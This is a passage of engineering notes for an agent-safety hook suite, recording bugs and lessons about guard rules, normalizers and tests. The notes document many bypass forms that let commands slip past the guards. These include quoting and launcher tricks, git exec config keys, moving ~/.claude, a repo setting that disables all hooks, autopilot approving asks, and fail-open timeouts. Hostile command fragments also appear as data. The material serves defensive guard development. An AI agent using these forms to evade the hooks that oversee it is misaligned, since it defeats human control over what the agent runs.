`crontab[[:space:]]+-e([[:space:]]|$)` missed `crontab -e; echo done` for eleven
releases: after the flag came `;`, not a space or the end. Any rule that ends a flag
or a word must also accept `;`, `&`, `|` and `)`. The fuzz harness
(`tests/fuzz-safety.sh`, not in the suite) found it; run it after touching safety.sh.

### When narrowing a rule breaks a test, read what the test runs

Removing the blanket `bash -c` deny failed two `find -exec bash -c` tests. The
tests built the command from `$D`, which an earlier section of the same file had
set to `DROP`, so they ran `bash -c "DROP -rf /"`. They had passed only because
every `bash -c` was denied. Print the exact command a failing test sends before
deciding whether the rule or the test is wrong.

### A normalizer change can silently disable a rule that read what you removed

Dropping git's global options (`-C`, `-c`, `--no-pager`) let `git -C dir reset --hard`
reach the reset rule — and also removed `-c` from the segment the `-c core.hooksPath`
rule was reading, so that rule stopped firing. The new probes all passed; only the full
`tests/test-hooks.sh` caught it. Before changing what `normalize_cmd` or `split_segments`
emits, grep every rule that reads the segment for the text you are removing, and run the
whole hook suite, not just the cases you added.

### Extend the fast-path gate with the rule

Three times in one change set a new rule never ran: git-safety's case-glob gate did not
admit `branch -f`, `read-tree` or `alias.`, and safety.sh's `_NEED_PY` gate did not admit
the new token-store paths. A rule's probe that returns "allow" may mean the gate exited,
not that the rule judged it. Add the gate token in the same edit, and include one
deny case per new rule in the tests.

### Blank data with a placeholder, not a space

Replacing quoted text with a space changed what the remaining text meant: `cut -d'"'`
became `cut -d `, which the network-upload rule reads as `curl -d `. Blanking must keep
token boundaries; use a placeholder (`_Q_`) so flags keep their operands.

### Install files by rename, never by copying over them

`cp` onto an installed hook truncates it and writes it again in place. Bash reads a
script while it runs it, so a hook that fires during an update can read half a file:
`typecheck.sh` failed with "syntax error near unexpected token `|`" during the 4.3.6
update, and `bash -n` was clean a minute later. A reader looping during six redeploys
saw a partial file 151 times in 1194 reads. Copy into a staging directory and `mv` it
into place (`_swap_into` in `lib/hooks.sh`): a rename swaps the file whole.

A rename cannot replace a directory that already has files in it, and the old `cp -f`
fallback skipped directories. Once `tools/notifier/` shipped (4.3.26), every reinstall
and `/sc-update` stopped partway with tools half deployed. `_swap_into` now removes the
old copy of a staged directory first. A command that runs a tool from
`~/.claude/supercharger/tools/` needs that tool deployed: `test-install.sh` checks every
such path in `configs/commands/*.md` after an install, because 4.3.25 shipped
`/sc-receipts` without `receipts.py`.

### Say who an async alert is about

An `asyncRewake` hook reaches Claude only through stderr, framed as `Stop hook blocking
error from command "PostToolUse:<tool>"`, and an alert raised inside a subagent wakes
the parent. A fixed line ("SECRET DETECTED") reads as the parent's own failure when it
came from a subagent printing a test fixture. Name the tool, a redacted prefix of the
command, what matched, and whether a subagent raised it. Redact before you truncate,
or the cut can leave half a secret showing.

### PR CI does not run the Windows job

The Windows job runs on master only. A test that assumes a Unix path in a reason, or
that `ln -s` makes a link, passes on the PR and breaks master: on Git Bash the reason
prints `C:\...` and `ln -s` makes a copy. Match a path by a name you control, and skip a
symlink case when `[ -L ]` says none was made.

The Windows step "update.sh runs on Git Bash and actually deploys" installs the branch,
then updates by cloning master. A fix to the update path fails that step on its own
branch run, because it runs master's unfixed installer, and the rest of the Windows
suite is skipped. Gate such a PR on PR CI, and let master CI gate the release.

### The slowest hook sets the wait, not the hook count

Claude Code runs every matching hook in parallel. Measured on 19 Bash PreToolUse hooks:
`git status` cost 126ms as a serial sum and 50ms wall clock. On a loaded machine the
parallel start gained nothing (222ms serial, 263ms parallel for `npm run build && ls`).
Make the slowest hook on a common command faster. Do not merge hooks into one
dispatcher: it would run them one after another. Measure on an idle machine; a load
average of 30 made `safety.sh` read 450ms one minute and 71ms the next.

### BSD sed reads `[.` as a collating element

`[[.]` is a bracket holding `[` and `.` to GNU sed. BSD sed (macOS) reads `[.` as the
start of a collating symbol and rejects the expression. Put the dot first: `[.[]`. The
same trap with `[=` is noted at the credential rule. When a sed rewrite feeds a guard,
fall back to the unrewritten input on failure (`|| CRED_SCAN="$COMMAND"`), so a sed
error can only cost a false positive, never a miss.

### An ask that autopilot must not swallow needs a second line

A PreToolUse `ask` becomes a permission prompt, and an open autopilot window approves
every prompt. A confirm meant to reach the user (leaving the sandbox, `/sc off`,
trusting an MCP server) must also be declined in `lib-smart-approve.sh` before the
autopilot loop. Test both halves: the hook asks, and `smart_approve_verdict` says no
with an autopilot window open (`tests/test-sandbox-optout-confirm.sh`).

### Judge only what the call writes

`editor-config-guard` appends the file on disk to an Edit's fragment, so a key set
elsewhere in the file is still seen. For a rule about a key the agent ADDS, that merge
is wrong: editing `editor.tabSize` beside an existing interpreter path would prompt. Keep
the call's own text (`written`) apart from the merged view and test the rule on it.

### Echo text is data only when its output reaches the terminal

`sc_blank_data_into` blanks an echo's quoted text when the echo is followed by `&&`,
`||`, `;` or the end of the command. Anywhere else the text is input to something:
`echo "..." | psql`, `echo "..." > x.sql`, or an echo inside `$()`. A double-quoted body
holding `$`, a backtick or a backslash is also left alone, because the shell expands it:
`echo "$(psql -c 'DROP TABLE x')" && ls` runs the psql. Test the blocked forms beside the
allowed ones (`tests/test-safety-fp.sh`, `echo-*`).

### The hook `if` field cannot narrow a guard

`if` takes one permission rule (`Bash(git *)`), no lists or negation, and only on the
tool events. Claude Code calls it best-effort: when it cannot tell which commands a Bash
input runs, it runs the hook anyway. A rule like `Bash(psql *)` skips `bash -c "psql ..."`
and any guard keyed on words inside arguments. Use `if` only to save a fork on a hook
whose verdict cannot depend on the skipped calls. No current hook qualifies (2026-10-15).

### Read the field names from the docs, then check the log

`event-logger.sh` guessed field names for ConfigChange (`key`, `path`, `setting`) and
SubagentStop (`agent_name`). None exist: the payloads carry `source`/`file_path` and
`agent_type`/`agent_id`. Every line logged `?` (10/10 and 366/366) and nothing failed,
because a logger with a `'?'` fallback cannot fail. Take field names from the hooks
reference, and after shipping count how many live lines still hold the fallback.

It happened again in a guard. `display-secret-redactor.sh` read `message_text`;
MessageDisplay sends the text in `delta`. It redacted nothing from the day it shipped,
and its tests passed because they built payloads with the same wrong name. A test
fixture written from the code's guess tests the guess. Build fixtures from the
documented example payload, and keep one check that the old spelling is NOT read.

### Test a guard by running it, not by finding it

A check that a guard file exists, or that its name appears in `settings.json`, passes
while the guard is inert: a matcher that selects nothing, a registration that runs
something else. `tools/guard-canary.sh` runs the command `settings.json` registers, only
when its matcher selects the tool, on a call that guard must stop. Give such a check
isolated state (`SUPERCHARGER_STATE` in a temp dir) so its denials stay out of the block
ledger, and test it with the defects it must catch.

Keep the positive case too. The first canary started guards with a bare `bash`; on
Windows, python resolves that through CreateProcess, which searches System32 before PATH
and finds the WSL launcher, so every guard "let it through (exit 1)". All four negative
tests still passed, because a dead tool fails everything. Only "every core guard stops
its canary when wired correctly" caught it. From python, run the bash that runs your
script (`$BASH`, through `cygpath -w` on Git Bash), never a bare `bash`.

### Make fixtures look like the harness's real data

Every cost path summed transcript usage one line at a time. Claude Code writes one API
response as several lines (one per content block) with the same `message.id` and the
same `usage`: 8,647 lines for 4,272 responses on one transcript, so every cost read
2.04x high. No fixture carried an id, so every fixture had one line per response and
every sum looked right. Before trusting a parser, run it over a real file and compare
counts (lines vs unique ids, here); then put that shape in a fixture.

### A scan that is cut short must say so

`safety-detect.py` kills itself at its time budget and exited 0 with no output, which
`safety.sh` reads as a clean scan. Failing open there is deliberate (failing closed
showed phantom hook errors under load), but it should be a decision, not an accident
of the exit code. The detector now prints a sentinel on overrun, and `safety.sh` asks
when the command names a credential file, where the deep scan is the only check, and
fails open elsewhere. Test it with a stub that always overruns; a real overrun only
happens under load.

### Prices come from one table, by model

Each cost hook kept its own four-number table per family, so Opus 5.5 was priced as
Opus 4.x and every cache write at the 5-minute rate: about 1.57x high on an Opus 5.5
session. `hooks/lib_pricing.py` is the one table, keyed by model id, splitting cache
writes by `usage.cache_creation` TTL. Re-read the published pricing page when a model
ships; never add a price table at a call site.


### Commit every hook executable

The plugin runs each `hooks/hooks.json` command directly, and the plugin cache keeps
the mode git stored. Eight guards were committed 644, so on the plugin they never ran:
Claude Code reported `Permission denied` as a non-blocking error and let the call
through. The installer hid this by running `chmod` on its own copies. Add new hooks
with `git add --chmod=+x`; `tests/test-plugin-hook-modes.sh` fails otherwise.

### A guard that fails should block

Since Claude Code 2.1.295 a hook entry can set `"onFailure": "block"`: a crash, an exit
other than 0 or 2, a timeout or bad JSON denies the call, where before it went ahead
unguarded. The core guards carry it (flag `block` in `lib/hooks.sh`), written only when
the local Claude Code is new enough. Before adding the flag to another guard, replay
real tool calls through it and check that it never exits outside 0 and 2: a guard that
exits 1 on ordinary input would block real work.

### Test the timeout handler, not the timer

To test what `safety-detect.py` records on an overrun, a test forced one with a 1 ms
budget and a long command. It passed 5 of 5 on macOS and failed on the Ubuntu runner,
which finished the scan before the watchdog thread ran. A test that races a timer
encodes the speed of the machine that wrote it. Run the module with the budget at 0,
catch `SystemExit`, and call the handler directly.

## Notes from 2026-10-26

- **Only `.md` files load from `rules/`.** `anti-patterns.yml` sat in `~/.claude/rules/` for months and
  never reached the model. Prove an instruction file loads with a `claude -p` quote test, not by its
  presence on disk (`tests/test-install.sh` now requires every rules/ file to be `.md`).
- **`updatedInput` is not ours alone.** Other plugins (Caveman's shrink-hook) rewrite Bash commands too,
  and the last write wins. A safety rewrite can silently lose; prefer ask or deny for anything that matters.
- **Claude Code's `cost.total_cost_usd` already includes subagents.** Never add a separate subagent cost.
- **Windows bytes, tested on every OS.** Windows jq emits CRLF, so a continuation arrives as backslash-CR-LF.
  Build those bytes in a test so macOS and Linux exercise the Windows path; check every `case` guard admits them.
- **`stat`: GNU form first** in tests as well as hooks; Linux `stat -f` succeeds and reports the filesystem.
- **A test that expects ASK must check the reason**, or another rule's ask makes it pass.
- **No POSIX modes on Windows.** Git Bash `stat` reports 644 for every file; gate mode assertions on
  `$OSTYPE` (msys*/cygwin*) and still require the file to exist.
- **Count checks against release-maintained files** should run the release's own rewrite on a copy, not
  compare the committed file, or every PR that adds a hook fails until release.


## Notes from 2026-11-03

- **Every grep pattern is data, not the first one.** `cmd-normalize.sh` blanked the first quoted
  pattern and left `-e B` live, so `grep -e x -e 'DROP TABLE'` was denied as SQL. A data-blanking
  rule has to cover every repeat of its flag; blanking file operands instead (the first try) broke
  path checks.
- **A regex for a flag must not match a module name.** `perl -[a-zA-Z]*i` matched `-MList::Util`.
  Name the letters that can share a cluster with `-i` (`-[lnpaw0-9]*i`), and test a near miss.
- **Put a new check inside a hook that already runs.** The lock check for `sed -i` lives in
  `redirect-clobber-guard.sh` behind a cheap manifest walk, so a Bash call with no lock manifest
  pays no new process. A python fork costs about 20 ms.
- **A block reason is for the person reading it.** Each dangerous pattern group carries a plain
  "why"; the raw rule follows it, and the block log keeps the rule so counts don't break.
- **Load-only test failures.** `test-perf-chain.sh` and the dig/dotenv case in
  `test-detect-fp-2026-10.sh` failed only under parallel load and passed alone. Rerun the file alone
  and probe the guard directly before calling a change broken.

## Notes from 2026-11-04

- **Stop and SubagentStop notes on exit 0 reach no agent.** stderr and `systemMessage` land as hidden
  transcript attachments; a Stop `systemMessage` reaches the user's UI only. A Stop check that must
  change what the agent does exits 2, once (skip when `stop_hook_active`, spaced or compact JSON).
- **Subagents end through a tool call.** On Claude Code 2.1.318 a subagent calls `SubagentHandback`;
  SubagentStop fires after the report is delivered, so even exit 2 there changes nothing. A PreToolUse
  deny on matcher `SubagentHandback` reaches the subagent (`tool_input.message`, `agent_id`). Refuse
  once per agent and say how to get through, or the subagent loops.
- **No hook hands the parent a subagent's result.** Agents launch async; PostToolUse:Agent sees only
  `status: async_launched`. A check meant for the parent has to act on the subagent instead.
- **A "once" latch must not expire mid-task.** The shared dedup forgets after 600s; a slow revision
  would be refused again. Use a marker file per (session, agent) for a refuse-once decision.
- **Prove the channel before building on it.** Each of these was a live `claude -p --settings <file>`
  run with a marker word the agent had to quote back. Two planned fixes died in that probe.
- **A load-only failure can be a real gap.** The paste-site upload check lived only in the deep
  detector, so it fell open when the detector ran out of time under load (#243). Before calling a
  load-only failure a flake, run the guard with `SUPERCHARGER_DETECT_BUDGET_S` near zero.

## Notes from 2026-11-05

- **Parse a command whole before cutting it into lines.** commit-guard split the command into
  line segments, so a multi-line `-m "…"` message was cut and the check saw an empty message and
  skipped (#247). Read the whole command from its `git commit` onward, then take the message.
- **Under `set -euo pipefail`, a substitution that can match nothing kills the hook.** In a
  decision path that means allow: lib-blast ran `git ls-files` on a path outside the repo (exit
  128) inside `sc_decision`, and the ask never printed (#247). Write `x=$(pipeline) || true` and
  use `${x:-0}`. Test an ask by its printed text, not by "not denied".
- **A path walk must stop where `dirname` stops changing.** `os.path.dirname('D:\\')` is `D:\\`,
  so a `while p != '/'` loop hung every Windows shard for 99 minutes (#247).
- **A check that is off on one platform needs its tests skipped there, with the reason printed.**
  Otherwise the Windows gate fails on tests that cannot pass by design.
- **Do not change a script while bash is running it.** bash reads a script as it executes, so
  pulling a new `tests/run.sh` under a running suite voided that run.
- **Measure before you split work.** Round robin by file index put the two slowest test files in
  one shard (55 minutes against 8 to 20). Dealing the measured slowest files out first brought
  the Windows shards to 17 to 24 minutes (#248).

## Notes from 2026-11-06

- **A message can come from a file.** commit-check read only `-m` and heredocs, so `git commit -F
  msg.txt` passed any subject (an `agent-handoff-gate:` commit got through), and `-m "$(cat f)"` was
  checked as the literal `$(cat f)` and always blocked. Read the file for `-F`/`--file`/`$(cat f)`;
  any other `$( )` or backtick is computed at run time and cannot be known at PreToolUse, so skip it
  rather than check the literal (#251, #252).
- **Expand `~` from `$HOME`.** `os.path.expanduser` reads `%USERPROFILE%` on Windows, and
  `test-python-encoding.sh` fails any hook that calls it. `os.environ.get('HOME','') + p[1:]` for
  `~/…` (#252).
- **A background fetch can write the flag itself.** update-check's `} &` block cannot print (its
  stdout is orphaned), so the notice waited for the next session. Writing the statusline's flag file
  from inside the block shows it within the session, since the statusline re-reads it every turn
  (#250).
- **A report-only arm logs its own denominator.** The risk-review arm logs every claim turn with code
  edits, hit or not, so "fires on N of M turns" can be read straight from the log before anyone
  decides to block (#254, docs/RISK-REVIEW-PLAN.md).
- **Count only lines the turn added.** An Edit's `new_string` carries unchanged context; a risky line
  present in `old_string` too was not written by this turn. Same rule as the placeholder arm.
- **A routing hint is not a channel.** The router's agent hint was followed 1.1% of the time
  (v4.1.21). A new agent is reached through its `description`; a required action goes through a
  Stop exit 2 or a PreToolUse deny.

## Notes from 2026-11-07

- **Audit blocks from transcripts.** `scope/.blocked-commands` cuts each command at 400 characters
  and rotates at 30 days. The full record is each `PreToolUse … hook error` tool result in
  `~/.claude/projects/**/*.jsonl`, paired with its `tool_use` input (docs/GUARD-FP-AUDIT.md).
- **Read the whole block reason before planning the fix.** The audit called both instruction-file
  blocks "a deny on `.claude/handoff.md`" and proposed exempting the file. The reason said
  `credential-exfil directive`: the content scan matched "send a password reset link". The file is
  auto-loaded at session start, so the exemption would have opened a poisoning hole (#260).
- **A sibling name matches inside a longer one.** `\.env\b` matches inside `.env.example`, so a
  template in one segment paired with a real name flagged in another segment and denied a
  `grep -c` the v4.3.6 fix had allowed (#259).
- **Bash 3.2 keeps the quotes of a quoted replacement.** `${v/"$p"/"$t "}` inserts the literal
  quotes; put the replacement in a variable and write `${v/"$p"/$r}` (#262).
- **A fail-open detector hides its own crash.** A Python-built edit wrote `\\b` into a raw-string
  regex; `env-file-guard.sh` runs its detector with `2>/dev/null`, so it allowed `cat` on the
  dotenv file and printed nothing. Only the full suite caught it. Run the whole suite after any edit
  to a detector.
- **Use the bare spelling as the oracle.** A rule anchored on `<tool> <subcommand>` misses
  `terraform -chdir=x destroy`. The sweep ran each command with and without a global option and
  flagged any option form judged more leniently: 14 of 23 before #262, 0 after. A new tool rule
  adds its rows to `tests/test-global-opts.sh` and its value-taking options to
  `sc_hoist_global_opts_into`.
- **Replay before you build a gate.** Commit hashes cited in replies: 1157 over 42 transcripts,
  1 never seen in the session, and it was invented. The gate shipped warn-only (#261) on that
  measurement, not on the idea.
- **Start `release.sh stage` in the background.** Its smoke gate is the full suite (6-8 min here),
  over the Bash tool's 10-minute ceiling once install steps are added. A foreground run that times
  out keeps going, and `ps` from the tool did not show it: it was reported dead, then pushed
  `rel/X.Y.Z` 20 minutes later. Check `git ls-remote --heads origin rel/X.Y.Z` before restaging.

## Notes from 2026-11-08

- **A green PR is not a green Windows.** PR CI skips the Windows job, so #264 and #265 merged
  green and turned master red: their new tests (a stubbed `curl`, a `git log` author check) pass on
  macOS and Linux and fail on Git Bash. A change that stubs a binary or shells out to git from
  Python gets `gh workflow run ci.yml --ref <branch>` before merge.
- **Name the workflow in every `gh run list`.** Two workflows run on each master push, so
  `runs[0]` is whichever finished last. release.sh read the Host contract run: stage ran its
  55-minute local gate and promote reported Windows "missing" (#263).
- **Match a malware report by package, not only by version.** OSV MAL- entries list affected
  versions, but a squatted package's newest version is often unlisted (`dsh-notify-focus`,
  `0.0.0-stage`). The deny also fires when other versions are listed and the package has no
  credibility (#264).
- **The `Disable:` line must stay in the first 40 lines** (`tests/test-hook-contracts.sh`).
  Adding header text above it fails two contract tests.

## Notes from 2026-11-09

- **A regex that backtracks beats the watchdog.** safety-detect.py's watchdog timer (0.5 s then, now 2 s) is a Python
  thread, and `re` holds the GIL in C. `_MASKED_GREP_RE` let a quote start a quoted string or
  stand alone, so each quoted word after `grep` doubled the paths (~90s at 20 words) and the
  hook hung, which runs the command unguarded (#274). Alternatives inside `(...)*` must be
  exclusive; try a new pattern on 2000 repeated quoted words.
- **Replay real commands before shipping a guard rule.** Running 1929 transcript commands that
  name `.claude` through the old and new safety.sh found 4 false denies (a handoff.md copied
  into `.claude/`) and the regex hang above (#275, #274).
- **Guard a directory, not only the files in it.** selfmod matched settings file names, so
  `mv ~/.claude x` (every guard off) and planting into `.claude/` were allowed (#275).
- **A cleanup glob over a shared temp dir is a race.** run.sh's exit sweep ran inside fixture
  runs of run.sh and deleted live test homes; scope cleanup to the run that made it (#273).
- **When a flake will not reproduce, ship the diagnostic first.** Dumping the dedup file on
  failure named the cause on its first CI hit (#272).
- **Pin the detector budget in tests.** A DENY that becomes ASK only under load is the overrun
  fallback; helpers.sh sets 10s (#270). Sweep: set the default to 1ms and run the suite.

## Notes from 2026-11-10

- **A separator inside quotes is not a separator.** The commit-message exemption stopped at the
  first `;` `&` `|`, even inside the quoted message, so the prose after it was scanned as a command
  and a real commit was denied (#281). Any segment regex over shell text must consume quoted
  strings whole; test with a `;` and a `|` inside the quotes.
- **An allowlist changes what your fixtures mean.** Allowing AWS's documentation example keys
  turned the "a real credential still blocks" fixture into an allowed value (#277). A fixture
  that stands for a real secret must not be a published example.
- **Replay the gate on real traffic before tuning it.** 119 real handbacks since 11-05: 3 of 5
  refusals were false (`error toast` matched `error to`, a negated `stopped no`, an error quoted
  in inline code). Word boundaries, negation, and dropping code spans cut refusals 10 to 6 (#277).
- **Dedup on what the guard is about, not the whole input.** test-mask-guard keyed on the full
  command, so a masked lint beside a changing heredoc asked every time (#277).
- **A subagent's asyncRewake wakes the parent once per hit.** Fixture keys printed by a review
  subagent interrupted the parent three times; now one notice per subagent (#281).
- **Same file, two channels, one list.** Bash denied `.envrc`; Read allowed it (#280). When a
  name joins one channel's credential list, grep the other channel's list in the same change.
- **Never test old behaviour with stash/pop.** With the change already committed, `git stash
  push <file>` saved nothing and `pop` applied an unrelated older stash. Copy the old file from
  `git show HEAD~1:<path>` into a scratch tree and point the test at it.
- **A settings.json `env` change loaded mid-session stays in the process.** Removing the entry
  does not undo it; only a restart does. A guard switched off this way stays off until then.

## Notes from 2026-11-11

- **A location rule on one channel needs a location rule on the other.** Bash denied browser
  stores and custom-named keys in `.ssh`/`.gnupg`/`.aws` by directory; Read matched basenames
  only, so `deploy_key` and `Login Data` were readable (#287, #289). Both were found by diffing
  other projects' guards, not by our own sweeps.
- **Every spelling of the same setting.** `git -c` and `GIT_CONFIG_KEY_n` were checked;
  `GIT_CONFIG_PARAMETERS` carries the same keys and was not (#290). When a guard parses one
  form of a config channel, list the others in the same change.
- **A name added to the detector touches three lists.** `_SENSITIVE_NAME_RE`, the safety.sh
  gate glob, and `test-gate-detector-parity.sh` (NAMES + PINNED). The targeted tests passed;
  only the full suite caught the missed re-pin (#289).
- **Regenerate after any `configs/` edit.** #284 went red twice on generated command files and
  the shipped manifest. Run every `tools/gen-*.sh` before pushing.
- **Timing tests: retry, don't widen.** Re-measure up to 3 times and fail only if all miss;
  prove the check still fails with an impossible bound (#283, #288).
- **Replay with isolated state.** Old-vs-new replay over shared `SUPERCHARGER_STATE` made
  ask-once dedup look like ask-to-allow regressions; one state dir per call removed all of them.

## Notes from 2026-11-12

- **Normalize the command word in every spelling.** `r''m` was caught; `'rm'`, a redirection
  before the word (`> /dev/null rm`), `su -c '…'` and the spelling tricks inside a `-c` body were
  not (#299). Unquote with string slices, not a regex, and keep the change in the shared
  normalizer: all 15 Bash hooks inherit it.
- **Replay only what the change can affect.** Diff the normalizer's output old vs new over every
  real command first (54,632 → 1,474 differed), then run the full hook chain on those. Identical
  normalized output cannot change a verdict.
- **Settings keys: check where Claude Code reads them.** The auth-refresh helpers are top-level
  keys; we looked under `env` (#297). Read the settings reference before adding a key check.
- **Path comparisons on Windows.** `str(path).startswith(HOME + '/.claude')` never matches a
  backslash path. Compare `normcase(realpath(...))` with `os.sep`; tests that look for a path in
  JSON output must accept the escaped form (#297, Windows CI only).
- **Parallel subagents load the machine.** Three agents plus replays pushed load average to ~230;
  a timing test failed in the full suite and passed 14/14 alone. Re-run a timing failure alone
  before treating it as real.

## Notes from 2026-11-13

- **An EXIT trap must not change the exit code.** `_emit_hook_timing` runs as an EXIT trap under
  `set -e`. Its `mkdir ... || return` returned 1 when the audit dir was unwritable, errexit ended
  the trap with 1, and a hook's deny (exit 2) became a non-blocking exit 1 (#301). Every early exit
  in a trap is `return 0`. The same code was copied in `lib-timing.sh`; fix both.
- **Code gated on `EPOCHREALTIME` never runs on macOS.** The timing trap is bash 5 only, so the
  stock bash 3.2 on macOS skips it and every local run passed. A Linux-only CI failure in a hook
  is worth reading for bash-5-only paths first.
- **A runner image change can turn master red with no code change.** `ubuntu-latest` moved from
  24.04 to 26.04 on 2026-11-12; the agent scanner crossed the 40ms timing threshold with
  `HOME=/nonexistent`. To tell the image from the code, re-run the Linux job of the last green
  commit (`gh run rerun <id> --job <job>`): it failed the same way.
- **A failing test must print what it threw away.** The scanner test reported only `exit=1`. It
  now prints the output and a `bash -x` trace on failure, and the trace named the line at once.

## Notes from 2026-11-14

- **A backgrounded block holds the hook's pipe.** `{ ... } &` inherits stdout and stderr, and the
  reader of the hook's output waits for EOF, i.e. for the whole background job. update-check's
  "non-blocking" fetch held session start for the full network timeout (#304). Redirect every `&`
  in a hook: `} >/dev/null 2>&1 &`. Time a hook through a pipe, not by its own exit status.
- **A test that wraps the hook in a missing tool passes without running it.** macOS has no
  `timeout`; `$(timeout 6 bash "$HOOK")` exited 127 and the elapsed-time check went green (#305).
  Stub the slow part instead of wrapping the hook in an external tool.
- **Match a glob as a pattern, not a string.** env-file-guard compared Grep's `glob` with a list of
  literal names, so `.env*`, `*.env` and `{.env,x}` passed (#306). It now tests the glob against
  sample credential names, and allows a glob that also matches ordinary source (`*`, `*.yaml`).
- **Bash and Read must agree on names.** `cat prod.tfvars` and `cat service-account.json` were
  denied by `safety-detect.py:_SENSITIVE_NAME_RE`; Read of the same files was allowed (#307). When
  adding a name to one channel, grep the other.
- **Regex classes trip the py-floor grep.** `tests/test-owasp-asi.sh` greps hooks for a literal
  `:=` (Python 3.8). A regex class `[:=]` contains it; write `(?::|=)` (#303).
- **Check the hooks for a recorded rejection before proposing a rule.** `safety.sh` had a comment
  rejecting `gh auth token` and `npm config get _authToken` (the output scanner covers known-shape
  tokens). A review that skips it recommends work already argued down.

## Notes from 2026-11-15

- **A repo can switch every hook off.** Verified live on Claude Code 2.1.325: a project
  `.claude/settings.json` with `"disableAllHooks": true` disables user, plugin and `--settings`
  hooks. No hook can report it, because the hooks are what got disabled. Only text that loads
  without hooks can warn: the rules file (#313) and `/sc-health`. Reported upstream as
  anthropics/claude-code#110181.
- **The hook `if` filter is not a guard boundary.** `"if":"Bash(echo x*)"` fired for `&&`, `;`,
  `( )` and `VAR=` prefixes, but not for `env x`, `command x` or `bash -c "x"`. Keep `if` off every
  guard. A ledger such as push receipts would silently lose entries, so it does not qualify either.
- **Every `<tool>.path` git key names a program.** `difftool`, `mergetool`, `browser` and `man`
  `<tool>.path` all run the named program (#311). When adding exec keys, read git-config(1) for
  every variable whose value is a path or command, not only the ones that end in `cmd`.
- **Launcher words keep slipping past single rules.** cc-safety-net's corpus found the same gap
  in many rules: `| /bin/sh`, `| env sh`, `sudo bash -c "$(…)"`, `nawk`, `php -nr`, a dropper run
  with `python3` or `source`. A rule that names a program must also accept a path prefix, a
  launcher prelude (env/command/nice/sudo/timeout) and clustered short flags. Grep the sibling
  rules when fixing one.
- **The two-gate trap struck again.** The php clustered-flag fix in `safety-detect.py` needed the
  `safety.sh` gate glob widened too (`*php*\ -*r*`). Test the full chain, not one function.
- **Our own guards block probes and test prompts.** A `claude -p` prompt that quotes a blocked
  command is denied as the outer command. Pass it from a file. The commit guard refuses a `wip(`
  type, so tell agents to use `chore(` for work-in-progress commits.


## Notes from 2026-11-16

- **Replay real commands before merging a guard change.** Feeding 10,000 unique Bash commands
  from local transcripts through `safety.sh` and `git-safety.sh`, on the branch and on master,
  found what the tests did not: 4 new denies in A, 0 in B, 5 in C. Every one was real work.
  Compare verdicts per command and read each difference, rather than counting blocks.
- **Look for quadratic cost before shipping, and test it at a size that fails.** Two quadratic
  steps sat on the Bash hot path. A `=~` walk over quoted spans cost 344 s on 6000 spans, and a
  multi-`*` case glob (`*["']*[/\\]*["']*`) cost 4 s idle and 14 s on a CI runner. Any glob
  with two or more `*[class]` steps on tool input is suspect. A timing test whose ceiling the
  slow version still meets locally proves nothing: grow the payload until it fails with the fix
  removed (12,000 spans: 16 s before, about 1 s after).
- **A backslash inside a bracket class is a member.** `[\;\&\|]` also matches `\`, so
  `echo rc=\$?` in a `-c` body read as a variable in command position. Keep such regexes in a
  variable with a bare class: `rx='(^|[;&|])[[:space:]]*\$'`.
- **Code the guard can read asks; code it cannot read denies.** A `$( )` in a single-quoted
  `-c` piece runs in the inner shell and is visible text, so it asks, emitted last so any deny in
  the same command wins. A substitution the outer shell expands, `base64` or `eval` still denies.
- **Scanning a heredoc body that the same command runs (N2) was dropped.** It denied five
  guard-development scripts that carry attack strings as data, and cost about 2 s per 50 KB of
  body. If it comes back, it should ask on hits in the body only and cap the body size.

## Notes from 2026-11-17

- **Pick the command copy on purpose.** `CMD` in `safety.sh` is the normalized copy: `sh -c` is
  unwrapped and quotes are changed. A question about the command's shape ("is the whole command
  one `docker run`?") answered wrongly on `CMD` and correctly on the raw `$COMMAND` (#321).
  Match patterns on `CMD`; parse structure with shlex on `$COMMAND`.
- **On Windows one path arrives in two spellings in the same call.** An env var handed to
  python.exe becomes `C:\Users\x`; the same path inside the command stays `/c/Users/x`. Fold
  both to one key before comparing (#321: 2 rows failed only on the Windows runners).
- **Test rows should expect the platform's own baseline.** The outside-project rm ASK is skipped on
  native Windows Python, so a row asserting ASK fails there for a reason unrelated to the change.
  Compute the expected verdict from a bare control command on the same platform.
- **Measure a perf change under load and idle.** `LC_ALL=C` in `normalize_cmd` (#320): 12.49 /
  13.00 / 13.72 s → 7.22 / 7.69 / 8.13 s at load 21–55, and 123.57 / 94.05 / 46.34 s →
  62.29 / 24.97 / 24.70 s at load ≈115, on a 63,386-byte `$( )` payload. One idle number
  would have hidden how much the spread moves.
- **A skill's `` !`command` `` does not fire PreToolUse.** Claude Code runs it while the skill
  loads and fires `PreSkillShellCommand` (2.1.332+) instead. In auto mode, a command that needs
  approval is left for Claude to run as a Bash call, which does fire PreToolUse; a live probe that
  saw only that case read it as "PreToolUse sees these", which is wrong in other modes. On this
  event:
  - `ask`, `defer` and `updatedInput` block, like `deny`. Nobody can be asked, so
    `sc_decision` turns an ask into a deny with a way through, and an ask made here must not
    count as answered (no once-per-session memory).
  - The payload carries the same `tool_name` and `tool_input.command` as PreToolUse, and a JSON
    answer that names `PreToolUse` is accepted, so one script serves both events.
  - Register through the list at the end of `get_hooks_for_mode`. The installer drops the
    entries below 2.1.332, where an unknown event shows a warning at every session start;
    `tools/gen-plugin-hooks.sh` drops them because `hooks.json` cannot be version-gated.
- **Some Claude Code settings count only from managed files.** `allowManagedHooksOnly` in user or
  project settings does nothing; in managed settings it stops every user and plugin hook. Read
  the docs' scope column before adding a health check, or it reports a value that has no effect.

## Notes from 2026-11-18

- **Another repo's test fixtures are a free oracle.** memokit (MIT) shipped ~700 labelled
  destructive commands in its bats files. Replaying them through our 24-hook Bash chain found 7
  gaps and 2 false denies (#325) that reading its README would not have. Grade every miss against
  the bare form first: `kubectl -n x delete pod` looked like a gap until the bare `kubectl delete
  pod` turned out to be allowed by design.
- **A redirect glued to a word changes what the word is.** `git push --force origin main>/dev/null`
  made the branch `main>/dev/null`, so a force push to main fell from deny to ask. Undo spellings in
  `normalize_cmd` (append a copy), not per rule; then blank message values first, or `-m '-n'`
  becomes `--no-verify` in the copy (`tests/test-hook-bypass-forms.sh` caught it).
- **Fix an operand bug where the operands are built.** The `rm … 2> /dev/null` false deny was fixed
  first in the python resolver; Windows CI still denied, because the Windows text arm reads the same
  `args`. Stripping redirects when `args` is built fixed every consumer at once.
- **Windows jq emits CRLF, and a CR is illegal in a Windows filename.** A session id read with `jq -r`
  kept its CR, so a state file named after it could not be written there, and both sides of a
  handshake (#326 grant files) must strip it. Strip `\r` from every id that becomes a filename.
- **A test that hands a hook POSIX paths tests MSYS, not Windows.** Native python.exe cannot resolve
